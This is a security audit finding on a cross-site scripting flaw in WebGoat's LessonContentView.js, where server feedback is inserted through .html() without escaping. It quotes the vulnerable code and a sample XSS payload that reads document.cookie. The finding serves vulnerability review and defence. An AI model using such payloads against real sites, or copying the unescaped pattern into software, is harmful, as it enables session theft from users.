### [HIGH] Stored/Reflected XSS via unsanitized HTML injection in lesson feedback/output
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:171-182`
- **CWE**: CWE-79
- **Evidence**:
```javascript
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    this.$curFeedback.show(400)
},

renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
    this.$curOutput.show(400)
},
```
- **Explanation**: The `feedback` and `output` values returned by the server are inserted into the DOM using `.html()` without any HTML escaping or sanitization. WebGoat lessons commonly reflect user-supplied attack input in these fields (e.g., SQL injection, XSS, or command injection exercises). An attacker can submit a payload such as `<img src=x onerror=alert(document.cookie)>`; when the server includes that payload in the JSON response, `renderFeedback` or `renderOutput` will execute it in the context of the WebGoat application. The `removeSlashesFromJSON` helper only strips backslash escapes and does not neutralize HTML. This leads to arbitrary client-side script execution, enabling session theft, UI redressing, or further attacks against the authenticated user. The same unsafe pattern is also used in `onErrorResponse` for `data.responseText`.
